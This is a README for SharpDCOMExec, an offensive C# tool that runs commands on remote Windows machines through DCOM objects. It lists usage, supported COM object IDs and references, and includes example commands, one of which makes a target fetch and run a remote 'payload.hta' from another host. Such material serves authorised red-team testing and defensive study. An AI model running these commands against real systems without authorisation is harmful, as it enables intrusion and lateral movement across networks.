# SharpDCOMExec

SharpDCOMExec is a C# utility for remote command execution using Distributed Component Object Model (DCOM). It instantiates specific remote COM objects to execute shell commands.

**Note:** Before trying anything or troubleshooting access issues, it is highly recommended to read this article on how DCOM permissions work:  
[DCOM without Administrator rights - The non-administrative possibility](https://simondotsh.com/infosec/2021/12/29/dcom-without-admin.html#the-non-administrative-possibility)

---

## Usage

```text
SharpDCOMExec.exe <Target> <Method> <Command> [User] [Pass]
```

### Arguments
* **Target:** The IP address or hostname of the remote machine.
* **Method:** The DCOM object/technique to use (see Supported Methods below).
* **Command:** The command or executable to run on the target.
* **User (Optional):** The username for authentication. Can be formatted as `DOMAIN\User`, `User@Domain`, or just `User` (for local accounts).
* **Pass (Optional):** The password for the specified user.

If `User` and `Pass` are omitted, the tool attempts to authenticate using your current session's token.

### Examples

**Using an explicit local account:**
```cmd
SharpDCOMExec.exe 192.168.1.10 MMC "calc.exe" "tester" "Password123"
```

**Executing a remote HTA via HTTP:**
Note: There is a template provided at `SharpDCOMExec/example.hta` in this repository.
```cmd
SharpDCOMExec.exe 192.168.1.10 HTA "http://192.168.1.50/payload.hta" "tester" "Password123"
```
---

## Supported Methods

The following COM objects are supported for execution:

* **MMC** (`{49B2791A-B1AE-4C90-9B8E-E860BA07F889}`) - Microsoft Management Console.
* **HTA** (`{3050F4D8-98B5-11CF-BB82-00AA00BDCE0B}`) - Executes via URL Moniker. Supports UNC paths, local file paths, and HTTP(S) URLs.
* **SHELLWINDOWS** (`{9BA05972-F6A8-11CF-A442-00A0C90A8F39}`) - Requires an active user desktop session (explorer.exe) on the target.
* **SHELLBROWSER** (`{C08AFD90-F2A1-11D1-8455-00A0C91F3880}`)
* **EXCEL** (`{00024500-0000-0000-C000-000000000046}`) - Requires Microsoft Excel installed on the target.
* **VISIO** (`{00021A53-0000-0000-C000-000000000046}`) - Requires Microsoft Visio installed on the target.

---

## References & Credits

* [BloodHound - Execute DCOM](https://bloodhound.specterops.io/resources/edges/execute-dcom)
* [CodeWhiteSec - LethalHTA](https://github.com/codewhitesec/LethalHTA)
* [WADComs - Impacket-DCOMExec](https://wadcoms.github.io/wadcoms/Impacket-DCOMExec/)